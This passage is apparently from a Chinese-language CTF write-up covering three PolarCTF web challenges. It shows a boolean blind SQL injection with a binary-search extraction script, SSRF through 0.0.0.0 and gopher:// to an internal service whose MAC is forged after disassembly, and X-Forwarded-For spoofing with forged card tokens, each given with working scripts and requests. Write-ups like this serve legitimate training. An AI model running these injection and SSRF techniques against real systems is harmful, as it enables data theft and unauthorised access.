Location: /dashboard
Set-Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVpZCI6MSwidXNlcm5hbWUiOiJreXViZXkifQ.ax0bYQ.eJRbkZMXkTKpvB-Je2LfrydEals; HttpOnly; Path=/
Content-Length: 207
```

```shell
$ curl -sS -i -m 20 -c /tmp/mahou.cookies -b /tmp/mahou.cookies -L -X POST 'http://ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090/login' --data-urlencode 'username=kyubey' --data-urlencode 'password=Kyub3y_polar_Contract_2026' | head -c 16000
HTTP/1.1 302 Found
Location: /dashboard
Set-Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVpZCI6MSwidXNlcm5hbWUiOiJreXViZXkifQ.ax0bYQ.eJRbkZMXkTKpvB-Je2LfrydEals; HttpOnly; Path=/
HTTP/1.1 405 Method Not Allowed
Allow: HEAD, OPTIONS, GET
```

`GET /dashboard`​ 返回 ​`HTTP/1.1 200 OK`​，​`Content-Length: 3565`​，页面显示 ​`契约者：kyubey`​，5 个 ​`查看档案`​ 链接都指向 ​`/girl?id=1`​ 到 ​`/girl?id=5`​。档案按 ​`id` 查询，先取一条正常记录做对照。

```http
GET /dashboard HTTP/1.1
Host: ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVpZCI6MSwidXNlcm5hbWUiOiJreXViZXkifQ.ax0bYQ.eJRbkZMXkTKpvB-Je2LfrydEals

HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 3565

<span class="who">契约者：<b>kyubey</b></span>
<a href="/girl?id=1">查看档案</a>
```

`/girl?id=1`​ 显示 ​`鹿目圆`​，武器 ​`弓箭`​，愿望 ​`成为魔法少女`​。把 ​`id`​ 换成 ​`1'`​ 后出现 MariaDB 1064，​`1 OR 1=1`​ 和 ​`1 AND 1=1`​ 都返回同一条，​`1 AND 1=2`​ 返回 ​`没有找到这位魔法少女的档案`​，所以 ​`id` 被拼进了 SQL，真假条件能控制记录是否出现。

```http
GET /girl?id=1%27 HTTP/1.1
Host: ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVpZCI6MSwidXNlcm5hbWUiOiJreXViZXkifQ.ax0bYQ.eJRbkZMXkTKpvB-Je2LfrydEals

HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<div class="brand"><span class="gem"></span><h1>欸？</h1></div>
<div class="err">(1064, &#34;You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near &#39;&#39;&#39; at line 1&#34;)</div>
```

```shell
$ for p in "'" "1'" "1 OR 1=1" "1 UNION SELECT 1,2,3" "1;SELECT 1" "1 AND 1=2" "1 AND 1=1"; do echo "=== $p"; curl -sS -m 10 -b /tmp/mahou.cookies -G --data-urlencode "id=$p" 'http://ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090/girl' | grep -E '<h1>|<td>|500|Internal|error|错误|无此|不存在' | head -8; done
=== '
<div class="brand"><span class="gem"></span><h1>欸？</h1></div>
<div class="err">(1064, &#34;You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near &#39;&#39;&#39; at line 1&#34;)</div>
=== 1'
<div class="brand"><span class="gem"></span><h1>欸？</h1></div>
<div class="err">(1064, &#34;You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near &#39;&#39;&#39; at line 1&#34;)</div>
=== 1 OR 1=1
<div class="brand"><span class="gem"></span><h1>鹿目圆</h1></div>
  <tr><th>武器</th><td>弓箭</td></tr>
  <tr><th>愿望</th><td>成为魔法少女</td></tr>
=== 1 UNION SELECT 1,2,3
<div class="brand"><span class="gem"></span><h1>结界发动 ✧</h1></div>
=== 1;SELECT 1
<div class="brand"><span class="gem"></span><h1>欸？</h1></div>
<div class="err">(1064, &#34;You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near &#39;SELECT 1&#39; at line 1&#34;)</div>
=== 1 AND 1=2
<div class="brand"><span class="gem"></span><h1>欸？</h1></div>
=== 1 AND 1=1
<div class="brand"><span class="gem"></span><h1>鹿目圆</h1></div>
  <tr><th>武器</th><td>弓箭</td></tr>
  <tr><th>愿望</th><td>成为魔法少女</td></tr>
```

`UNION`​ 方向试过不通，原因是 WAF 对 ​`UNION SELECT`​ 组合返回 ​`检测到非法关键字，请求已拦截。`​；单独的 ​`1 union`​ 落到 SQL 语法错误 ​`near '' at line 1`​。​`1 AND (SELECT 1)`​ 和 ​`1 AND substring('a',1,1)='a'`​ 仍能返回 ​`鹿目圆`，盲注条件可以继续用。

```http
GET /girl?id=1%20UNION%20SELECT%201,2,3--%20- HTTP/1.1
Host: ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVpZCI6MSwidXNlcm5hbWUiOiJreXViZXkifQ.ax0bYQ.eJRbkZMXkTKpvB-Je2LfrydEals

HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<div class="brand"><span class="gem"></span><h1>结界发动 ✧</h1></div>
<div class="err">检测到非法关键字，请求已拦截。</div>
```

```shell
$ for p in "1 AND (SELECT 1)" "1 AND substring('a',1,1)='a'" "1 AND database()"; do echo "=== $p"; curl -sS -m 10 -b /tmp/mahou.cookies -G --data-urlencode "id=$p" 'http://ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090/girl' | grep -E '<h1>|<td>|class="err"' | head -6; done
=== 1 AND (SELECT 1)
<div class="brand"><span class="gem"></span><h1>鹿目圆</h1></div>
=== 1 AND substring('a',1,1)='a'
<div class="brand"><span class="gem"></span><h1>鹿目圆</h1></div>
=== 1 AND database()
<div class="brand"><span class="gem"></span><h1>欸？</h1></div>
<div class="err">没有找到这位魔法少女的档案</div>
```

我用 ​`1 AND (条件)`​ 作 oracle，条件为真时页面有 ​`鹿目圆`​，为假时没有。脚本登录一次后，对 ​`LENGTH(expr)>=i`​ 判长度，对 ​`ORD(SUBSTR(expr,i,1))` 做 0 到 255 二分，逐字符取回表达式。数据库名、版本、用户、表名和列名都从这一个 oracle 拿到。

```python
import requests

B = 'http://ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090/girl'
s = requests.Session()
s.post(B.replace('/girl', '/login'), data={'username': 'kyubey', 'password': 'Kyub3y_polar_Contract_2026'}, timeout=10)

def truth(cond):
    r = s.get(B, params={'id': f'1 AND ({cond})'}, timeout=10)
    return '鹿目圆' in r.text and '结界发动' not in r.text

def extract(expr, maxlen=200):
    out = ''
    for i in range(1, maxlen + 1):
        lo, hi = 0, 255
        if not truth(f'LENGTH({expr})>={i}'):
            break
        while lo < hi:
            mid = (lo + hi) // 2
            if truth(f'ORD(SUBSTR({expr},{i},1))>{mid}'):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    return out

for expr in [
    'DATABASE()',
    'VERSION()',
    'USER()',
    "(SELECT GROUP_CONCAT(TABLE_NAME) FROM information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE())",
    "(SELECT GROUP_CONCAT(COLUMN_NAME) FROM information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='users')",
    "(SELECT GROUP_CONCAT(COLUMN_NAME) FROM information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='magical_girls')",
    "(SELECT GROUP_CONCAT(COLUMN_NAME) FROM information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='soul_gem')",
]:
    print(expr, '=>', extract(expr))
```

```text
DATABASE() => mahou
VERSION() => 11.8.9-MariaDB-0+deb13u1 from Debian
USER() => mahou@127.0.0.1
(SELECT GROUP_CONCAT(TABLE_NAME) FROM information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE()) => users,magical_girls,soul_gem
(SELECT GROUP_CONCAT(COLUMN_NAME) FROM information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='users') => id,username,password,role
(SELECT GROUP_CONCAT(COLUMN_NAME) FROM information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='magical_girls') => id,name,jp_name,weapon,color,wish
(SELECT GROUP_CONCAT(COLUMN_NAME) FROM information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='soul_gem') => id,owner,flag
```

`soul_gem`​ 的列直接给出 ​`id,owner,flag`​，目标落在 ​`flag`​。把表达式换成 ​`(SELECT GROUP_CONCAT(flag) FROM soul_gem)`，同一套二分脚本只打印这一列。

```python
import requests

B = 'http://ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090/girl'
s = requests.Session()
s.post(B.replace('/girl', '/login'), data={'username': 'kyubey', 'password': 'Kyub3y_polar_Contract_2026'}, timeout=10)

def truth(cond):
    r = s.get(B, params={'id': f'1 AND ({cond})'}, timeout=10)
    return '鹿目圆' in r.text and '结界发动' not in r.text

def extract(expr, maxlen=500):
    out = ''
    for i in range(1, maxlen + 1):
        lo, hi = 0, 255
        if not truth(f'LENGTH({expr})>={i}'):
            break
        while lo < hi:
            mid = (lo + hi) // 2
            if truth(f'ORD(SUBSTR({expr},{i},1))>{mid}'):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    return out

print(extract('(SELECT GROUP_CONCAT(flag) FROM soul_gem)'))
```

```text
flag{polar_magical_girl}
```

取 ​`CONCAT(id,':',owner,':',flag)`​ 时得到 ​`1:ÿÿÿ:flag{polar_magical_girl}   `​，​`owner`​ 的 ​`ÿÿÿ`​ 是逐字节解码出来的结果，​`flag`​ 字段是干净字符串。最后再用等式条件直接问数据库，正确值让 ​`鹿目圆`​ 出现，错误值让页面回到 ​`欸？`，结果对得上。

```http
GET /girl?id=1%20AND%20%28SELECT%20flag%20FROM%20soul_gem%20WHERE%20id%3D1%29%3D%27flag%7Bpolar_magical_girl%7D%27 HTTP/1.1
Host: ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVpZCI6MSwidXNlcm5hbWUiOiJreXViZXkifQ.ax0bYQ.eJRbkZMXkTKpvB-Je2LfrydEals

HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<div class="brand"><span class="gem"></span><h1>鹿目圆</h1></div>
```

```http
GET /girl?id=1%20AND%20%28SELECT%20flag%20FROM%20soul_gem%20WHERE%20id%3D1%29%3D%27flag%7Bwrong%7D%27 HTTP/1.1
Host: ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVpZCI6MSwidXNlcm5hbWUiOiJreXViZXkifQ.ax0bYQ.eJRbkZMXkTKpvB-Je2LfrydEals

HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<div class="brand"><span class="gem"></span><h1>欸？</h1></div>
```

```python
import requests

B = 'http://ebe67867-b2c9-49cf-8b05-70599b9d1424.game.polarctf.com:8090/girl'
s = requests.Session()
s.post(B.replace('/girl', '/login'), data={'username': 'kyubey', 'password': 'Kyub3y_polar_Contract_2026'}, timeout=10)

flag = 'flag{polar_magical_girl}'

for candidate in [flag, 'flag{wrong}']:
    r = s.get(B, params={'id': f"1 AND (SELECT flag FROM soul_gem WHERE id=1)='{candidate}'"}, timeout=10)
    print(candidate, '鹿目圆' in r.text and '结界发动' not in r.text)
```

```text
flag{polar_magical_girl} True
flag{wrong} False
```

flag{polar_magical_girl}

### 内网的窥视者

访问题给地址，回来一个 PolarD&N 网页快照页面，表单只有 ​`url`​ 参数，输入框占位符写着 ​`http://0.0.0.0/`​。响应头给出 ​`Server: Apache/2.4.46 (Unix)`​ 和 ​`X-Powered-By: PHP/7.2.33`，说明页面后面是 PHP 抓取逻辑。

```shell
$ curl -sS -i --max-time 15 http://e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090/
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Server: Apache/2.4.46 (Unix)
X-Powered-By: PHP/7.2.33

  <h1>PolarD&N 网页快照服务</h1>
  <p class="muted">输入一个 URL，我们把页面内容抓取回来给你看。</p>
  <form method="get" action="">
    <input name="url" value="" placeholder="http://0.0.0.0/">
    <button type="submit">抓取</button>
  </form>
```

页面把输入交给后端抓取，所以先比较几个目标。​`127.0.0.1`​、​`localhost`​、​`file:///etc/passwd`​ 都被拦，​`0.0.0.0`​ 却把页面自己抓了回来。白名单只盯住了回环地址，没有处理 ​`0.0.0.0`。

```shell
$ U='http://e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090/'
$ for p in 'http://127.0.0.1/' 'http://localhost/' 'file:///etc/passwd' 'http://0.0.0.0/'; do
>   echo "===== $p"
>   curl -sS -G --max-time 10 "$U" --data-urlencode "url=$p" | sed -n '/<pre>/,/<\/pre>/p'
> done
===== http://127.0.0.1/
  <pre>[!] 该地址不在允许访问的范围内。</pre>
===== http://localhost/
  <pre>[!] 该地址不在允许访问的范围内。</pre>
===== file:///etc/passwd
  <pre>[!] 该地址不在允许访问的范围内。</pre>
===== http://0.0.0.0/
  <pre>&lt;!doctype html&gt;
&lt;html lang=&quot;zh-CN&quot;&gt;
```

题面给了内网端口范围，于是把 ​`20000-20099`​ 逐个丢进 ​`url`​ 参数。只有 ​`20053` 没有返回常见的读取失败，连接建立后一直等待，说明上面不是普通 HTTP 服务。

```shell
$ U='http://e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090/'
$ for p in $(seq 20000 20099); do
>   r=$(curl -sS -G --max-time 5 "$U" --data-urlencode "url=http://0.0.0.0:$p/" | tr -d '\n')
>   case "$r" in
>     *"抓取失败：无法读取该地址"*) continue ;;
>     *) echo "PORT $p => ${r:0:800}" ;;
>   esac
> done
curl: (28) Operation timed out after 5001 milliseconds with 0 bytes received
PORT 20053 =>
DONE
```

同一个快照接口还能取到 ​`/vaultd.bin`​。第一次通过页面取回的副本里出现了大量 ​`efbfbd`​，这是页面按文本输出二进制时留下的替换字符，不能直接反汇编。改从站点根路径直接取文件，得到 ​`55184` 字节的完整 ELF。

```shell
$ curl -sS -i --max-time 15 http://e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090/vaultd.bin | head -8
HTTP/1.1 200 OK
Accept-Ranges: bytes
Content-Length: 55184
Content-Type: application/octet-stream
Etag: "d790-65d292b042c40"
Server: Apache/2.4.46 (Unix)

$ curl -sS -o vaultd_clean.bin --max-time 20 'http://e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090/vaultd.bin'
$ file vaultd_clean.bin; stat -c %s vaultd_clean.bin; sha256sum vaultd_clean.bin
vaultd_clean.bin: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, stripped
55184
f25cd7f6d191f2ecb88299612a8837348d7ed551041518d28aa7623f5e43cd17
```

`strings`​ 把服务字符串和命令一起列了出来。协议横幅是 ​`+PALAIS-VAULT/1`​，命令里有 ​`HELLO`​、​`LIST`​、​`CHAL`​、​`SIGN`​、​`GET `​、​`QUIT`​，​`GET`​ 的用法原文是 ​`-ERR usage: GET  <name> <mac>`。

```shell
$ strings -a -t x -n 3 vaultd_clean.bin | grep -Ei 'PALAIS|CHAL|SIGN|GET |mac\(|keystream|prng|selftest|H\('
b04e flag
b05e H(flag)        = %016llx
b078 hello vault
b09e H(<8x00>)      = %016llx
b0b8 prng[0..3]     =
b0d2 keystream16    =
b0e4 mac(flag)      = %016llx
b0fe flag{test}
b109 enc(flag{test}) =
b188 usage: vaultd --selftest | --encrypt <keyfile> | --serve --port N --key F --blob F
b1e0 +PALAIS-VAULT/1
b1f0 -ERR no challeng-ERR usage: GET  <name> <mac>
```

`gopher://`​ 可以把原始字节送进 ​`0.0.0.0:20053`​。直接发一条命令会一直等，末尾补上 ​`QUIT` 后连接结束，快照接口才把回显吐出来。下面这条请求实际送到快照接口的是外层再编码后的 URL。

```http
GET /?url=gopher%3A%2F%2F0.0.0.0%3A20053%2F_CHAL%250aSIGN%250aQUIT%250a HTTP/1.1
Host: e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090
Accept: */*
```

```shell
$ python3 - <<'PY'
import urllib.request, urllib.parse, re, html
base='http://e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090/'
payload='CHAL\nSIGN\nQUIT\n'
p=''.join('%%%02x'%ord(c) if (ord(c)>127 or c in ' %?#\r\n') else c for c in payload)
u=base+'?url='+urllib.parse.quote('gopher://0.0.0.0:20053/_'+p,safe='')
b=urllib.request.urlopen(u,timeout=8).read().decode('utf8','surrogateescape')
print(html.unescape(re.search(r'<pre>(.*?)</pre>',b,re.S).group(1)))
PY
+d2518fd1086354f0
+540834a0d324e9d9
```

`CHAL`​ 返回 8 字节随机数的十六进制，​`SIGN`​ 对同一个 challenge 返回固定结果。​`LIST`​ 只有 ​`+flag`​，​`GET flag 0`​ 返回 ​`-ERR denied`​，​`GET FLAG 0`​ 返回 ​`-ERR unknown name`​，所以服务端只认小写 ​`flag`，并且必须交对 MAC。

```shell
$ python3 - <<'PY'
import urllib.request, urllib.parse, re, html
base='http://e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090/'
def gopher(payload):
    p=''.join('%%%02x'%ord(c) if (ord(c)>127 or c in ' %?#\r\n') else c for c in payload)
    u=base+'?url='+urllib.parse.quote('gopher://0.0.0.0:20053/_'+p,safe='')
    b=urllib.request.urlopen(u,timeout=8).read().decode('utf8','surrogateescape')
    return html.unescape(re.search(r'<pre>(.*?)</pre>',b,re.S).group(1))
print(repr(gopher('HELLO\r\nQUIT\r\n')))
print(repr(gopher('LIST\r\nQUIT\r\n')))
print(repr(gopher('GET flag 0\r\nQUIT\r\n')))
PY
'+PALAIS-VAULT/1\r\n'
'+flag\r\n'
'-ERR denied\r\n'
```

本地直接运行 ​`--selftest`​ 后，算法有了可核对的样本。​`H(flag)`​ 是 ​`3d895ac680798154`​，演示用的 ​`mac(flag)`​ 是 ​`3caa1fa109d24cbb`​，两者异或正好是 ​`0123456789abcdef`。这说明 MAC 不是一个独立摘要，而是某个秘密值同一个 hash 的异或。

```shell
$ ./vaultd_clean.bin --selftest
H(flag)        = 3d895ac680798154
H(hello vault) = 6e6a30da5f240030
H(<8x00>)      = b4e89dd2f3dd239b
prng[0..3]     = 60976dcb4b5969fc 9d387ebe5d6d52a0 6a30bcb20fdec79a 0122c2c3141ac3cb
keystream16    = fc69594bcb6d9760a0526d5dbe7e389d
mac(flag)      = 3caa1fa109d24cbb
enc(flag{test}) = 9a05382cb019f213d42f
```

`objdump -d -M intel vaultd_clean.bin > vaultd.dis`​ 后，​`0x4016f0`​ 是 hash，​`0x401770`​ 是 keystream，​`0x401e7a`​ 是 ​`GET`​ 分支。​`0x4016f0`​ 把状态 ​`rdx`​ 从 ​`0x9e3779b97f4a7c15`​ 起算，每个输入字节先加这个常数、再同状态异或、再乘 ​`0xc2b2ae3d27d4eb4f`​，然后右移 ​`0x1d`​ 异或并加 ​`0x165667b19e3779f9`​；收尾再右移 ​`0x20`​ 异或、乘 ​`0x9fb21c651e98df25`​、右移 ​`0x1d` 异或。

```asm
4016ff: movabs rdx,0x9e3779b97f4a7c15
40170c: movabs r8,0xc2b2ae3d27d4eb4f
401716: movabs rcx,0x165667b19e3779f9
401728: movzx  eax,BYTE PTR [rdi]
40172f: add    rax,r9
401732: xor    rax,rdx
401735: imul   rax,r8
40173c: shr    rdx,0x1d
401740: xor    rdx,rax
401743: add    rdx,rcx
40174e: shr    rax,0x20
401752: xor    rdx,rax
40175f: imul   rdx,rax
40176a: xor    rax,rdx
```

`0x401e7a`​ 对用户送来的 name 调 ​`strlen`​，把这片字节交给同一个 hash，再把 hash 结果同 ​`0x40e390`​ 里的 secret 异或，按 ​`%016llx`​ 格式化成服务端期待的 MAC；随后 ​`strcmp`​ 比较 name 是否等于 ​`flag`​，再比较用户 MAC 和刚算出的字符串。这条数据流把认证压成了一个 64 位异或值，challenge 的 ​`SIGN`​ 分支 ​`0x401cd6` 也把 challenge 的 hash 同同一个 secret 异或后输出。

```asm
401cd6: lea    rcx,[rip+0xc6ab]        # 0x40e388
401ce7: mov    r10,QWORD PTR [rip+0xc6a2]  # 0x40e390
401d10: movzx  eax,BYTE PTR [rcx]
401d1a: xor    rax,rdx
401d1d: imul   rax,rdi
401d2b: lea    rdx,[rax+rsi*1]
401d43: xor    rax,rdx
401d60: imul   rax,rdx
401d6e: xor    r10,rax
401e82: mov    r14,QWORD PTR [rip+0xc507]  # 0x40e390
401f1b: xor    r14,rax
401f24: xor    rcx,r14
401f3e: call   404d86                      # strcmp(name, "flag")
401f5a: call   404c8b                      # strcmp(mac, expected)
```

两组线上 ​`CHAL/SIGN`​ 用 ​`H(challenge) ^ sign`​ 算出的 secret 完全相同，都是 ​`9b1eaab30069d583`​。有了 secret，​`flag`​ 的 MAC 就是 ​`9b1eaab30069d583 ^ 3d895ac680798154 = a697f075801054d7`。

```python
import html
import re
import urllib.parse
import urllib.request

BASE = "http://e54b2172-6833-4251-9d3d-7ee2e14b5c36.game.polarctf.com:8090/"
MASK = (1 << 64) - 1

def gopher(payload):
    inner = "".join("%%%02x" % ord(ch) if ch in " %?#
" else ch for ch in payload)
    url = BASE + "?url=" + urllib.parse.quote("gopher://0.0.0.0:20053/_" + inner, safe="")
    body = urllib.request.urlopen(url, timeout=8).read().decode("utf-8", "surrogateescape")
    return urllib.parse.unquote(html.unescape(re.search(r"<pre>(.*?)</pre>", body, re.S).group(1)))

def h(data):
    state = 0x9e3779b97f4a7c15
    for byte in data:
        value = (byte + 0x9e3779b97f4a7c15) & MASK
        value ^= state
        value = (value * 0xc2b2ae3d27d4eb4f) & MASK
        state = (value ^ (value >> 29)) & MASK
        state = (state + 0x165667b19e3779f9) & MASK
    value = state ^ (state >> 32)
    value = (value * 0x9fb21c651e98df25) & MASK
    return value ^ (value >> 29)

def keystream(seed, words):
    out = bytearray()
    for _ in range(words):
        seed ^= (seed << 21) & MASK
        seed ^= seed >> 35
        seed ^= (seed << 4) & MASK
        seed = (seed * 0x2545f4914f6cdd1d) & MASK
        out.extend(seed.to_bytes(8, "little"))
    return bytes(out)

pairs = []
for _ in range(2):
    lines = gopher("CHAL\nSIGN\nQUIT\n").splitlines()
    pairs.append((bytes.fromhex(lines[0].lstrip("+")), int(lines[1].lstrip("+"), 16)))
secrets = {h(challenge) ^ signature for challenge, signature in pairs}
assert len(secrets) == 1
secret = secrets.pop()
mac = h(b"flag") ^ secret
result = gopher(f"GET flag {mac:016x}\nQUIT\n").strip().lstrip("+")
ciphertext = bytes.fromhex(result)
stream = keystream(secret, 8)
flag = bytes(byte ^ stream[index] for index, byte in enumerate(ciphertext))
print(flag.decode())
```

这段脚本直接从线上取 challenge，恢复 secret，伪造 MAC，取回密文，再用 ​`0x401770`​ 的 xorshift 加乘常数生成 keystream 解密。密钥流每个 64 位字按小端写出，前 4 个字正好对应 selftest 的 ​`fc69594bcb6d9760a0526d5dbe7e389d9ac7de0fb2bc306acbc31a14c3c22201`。

```shell
$ python3 solve.py
flag{78033e22-0d2e-4bec-9835-dbde4eb3df7b}
```

flag{78033e22-0d2e-4bec-9835-dbde4eb3df7b}

‍

‍

‍

‍

### 一起组乐队吧

访问 ​`http://7af4872e-e830-4cd9-81df-9bf490bbbca7.game.polarctf.com:8090/`​，回来一张招新页。表单字段只有 ​`grade`​、​`name`​、​`instrument`​，提交地址写在内联脚本里：​`fetch('/api/join/', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) })`​。招收规则里写着校园网出口 IP 为 ​`127.0.0.1`​，报名成功后的处理又调用 ​`window._0x2e(data.no)`，这两处把下一步指向了提交接口和部员证链接。

先把页面和脚本落盘，确认要读的就是服务端当时的文件。

```shell
$ curl -sS --max-time 20 'http://7af4872e-e830-4cd9-81df-9bf490bbbca7.game.polarctf.com:8090/' -o target_band.html && wc -c target_band.html
25921 target_band.html
$ curl -sS --max-time 20 'http://7af4872e-e830-4cd9-81df-9bf490bbbca7.game.polarctf.com:8090/assets/app.js' -o target_band_app.js && wc -c target_band_app.js
822 target_band_app.js
```

`target_band.html`​ 的脚本先校验三个非空字段，再把它们原样塞进 JSON。响应里的 ​`data.no`​ 会传给 ​`window._0x2e`​，生成 ​`cardLink`​ 的 ​`href`。

```text
var payload = {
  grade: document.getElementById('grade').value.trim(),
  name: document.getElementById('name').value.trim(),
  instrument: document.getElementById('instrument').value.trim()
};

fetch('/api/join/', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify(payload)
})

function showDone(data) {
  ...
  if (data.no && typeof window._0x2e === 'function') {
    document.getElementById('cardLink').href = window._0x2e(data.no);
    passBox.hidden = false;
  }
}
```

直接提交被接口挡住，响应码是 ​`403 Forbidden`​，错误码是 ​`NOT_LOCAL_STUDENT`​。这说明报名接口确实在看请求来源，规则里的 ​`127.0.0.1` 有用途。

```http
POST /api/join/ HTTP/1.1
Host: 7af4872e-e830-4cd9-81df-9bf490bbbca7.game.polarctf.com:8090
Content-Type: application/json
Content-Length: 54

{"grade":"大一","name":"test","instrument":"guitar"}

HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8
Content-Length: 117

{"ok":false,"msg":"你不是本校学生，无法报名，请认真阅读报名规则。","code":"NOT_LOCAL_STUDENT"}
```

把规则里的地址放进 ​`X-Forwarded-For`​ 后，同一个请求返回 ​`200 OK`​，并带出 ​`no`​。​`X-Real-IP`​、​`Client-IP`​、​`Forwarded`​、​`X-Originating-IP`​ 试过后都回到 ​`403 NOT_LOCAL_STUDENT`​，这里生效的是 ​`X-Forwarded-For`​。再发一次得到 ​`no=6`，说明报名编号在增长，编号可枚举。

```http
POST /api/join/ HTTP/1.1
Host: 7af4872e-e830-4cd9-81df-9bf490bbbca7.game.polarctf.com:8090
X-Forwarded-For: 127.0.0.1
Content-Type: application/json
Content-Length: 54

{"grade":"大一","name":"test","instrument":"guitar"}

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"ok":true,"no":5,"name":"test","grade":"大一","instrument":"guitar","hint":"请用本页生成的电子部员证访问 card.php"}
```

`target_band_app.js`​ 只有 822 字节，里面直接写出了部员证的生成算法。三个 Base64 字符串解出 ​`card.php?c=`​、​`N2`​、​`K0O`​，密钥字节是 ​`K0N2`​，每条字节再加 ​`0x5a * (i + 1)`​，最后补一个校验字节。拿到 ​`no`​ 后不需要猜 token，​`no=1` 也能直接算出来。

```text
var _0xa3 = ['Y2FyZC5waHA/Yz0=', 'TjI=', 'SzBP'];
var _0xf1 = 0x5a;

function _0x5b(no) {
  var a = _0xc7(2);
  var b = _0xc7(1);
  var k = [a.charCodeAt(0), a.charCodeAt(1), b.charCodeAt(0), b.charCodeAt(1)];
  var v = [(no >>> 24) & 255, (no >>> 16) & 255, (no >>> 8) & 255, no & 255];
  var o = [];
  for (var i = 0; i < 4; i++) {
    o[i] = ((v[i] ^ k[i]) + _0xf1 * (i + 1)) & 255;
  }
  o[4] = (o[0] * 3 + o[1] * 5 + o[2] * 7 + o[3] * 11) & 255;
  ...
}
```

按这个公式算 ​`no=1`​ 得到 ​`c=peRcm5A`​。访问 ​`card.php?c=peRcm5A`​ 后，页面标题是 ​`田井中 律 · 电子部员证`​，角色是 ​`部长`​，备注给出 flag 前半段和另一个内网地址。同算法跑 ​`1`​ 到 ​`10`​ 时，​`#001`​ 到 ​`#006`​ 都能打开，​`peRcnaY`​ 起显示 ​`凭证无效`。

```http
GET /card.php?c=peRcm5A HTTP/1.1
Host: 7af4872e-e830-4cd9-81df-9bf490bbbca7.game.polarctf.com:8090
Accept: */*

HTTP/1.1 200 OK
Content-Type: text/html

<title>田井中 律 · 电子部员证</title>
<h1>田井中 律</h1>
<span class="role">部长</span>
<dt>部员编号</dt><dd>#001</dd>

<b>部长的私密备注</b><br />只给下一任部长看：<code>flag{c4b593972f67d4ce</code><br /><br />排练室的排期我放内网了，<code>http://127.0.0.1:8080/flag</code>，外面访问不到，别再拿 U 盘拷来拷去了。有任何问题请联系部长。
```

```text
peRcm5A #001 田井中 律 部长
peRcmG8 #002 平泽 唯 部员
peRcmXo #003 秋山 澪 副部长
peRcnrE #004 琴吹 紬 部员
peRcn7w #005 test 新部员
peRcnJs #006 test 新部员
peRcnaY 凭证无效
```

部长证页面比普通部员证多出一块 ​`本周排练室空闲查询`​。表单把输入作为 ​`url`​ 交给 ​`/api/book/`​，页面脚本读取 ​`d.body`​ 显示，服务端会替请求者取这个地址。这个接口正好能把备注里的 ​`http://127.0.0.1:8080/flag` 取回来。

```text
var url = document.getElementById('u').value.trim();
fetch('/api/book/', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ url: url })
})
.then(function (r) { return r.json().catch(function () { return {}; }); })
.then(function (d) {
  out.hidden = false;
  out.textContent = d.body || d.msg || '没有返回内容。';
})
```

把内网地址丢给 ​`/api/book/`​，返回体里出现 flag 后半段。​`http://127.0.0.1:8080/`​ 返回 ​`not found`​，​`http://127.0.0.1:8080/flag` 返回负责人备注，路径判断到这里落地。

```http
POST /api/book/ HTTP/1.1
Host: 7af4872e-e830-4cd9-81df-9bf490bbbca7.game.polarctf.com:8090
Content-Type: application/json
Content-Length: 36

{"url":"http://127.0.0.1:8080/flag"}

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

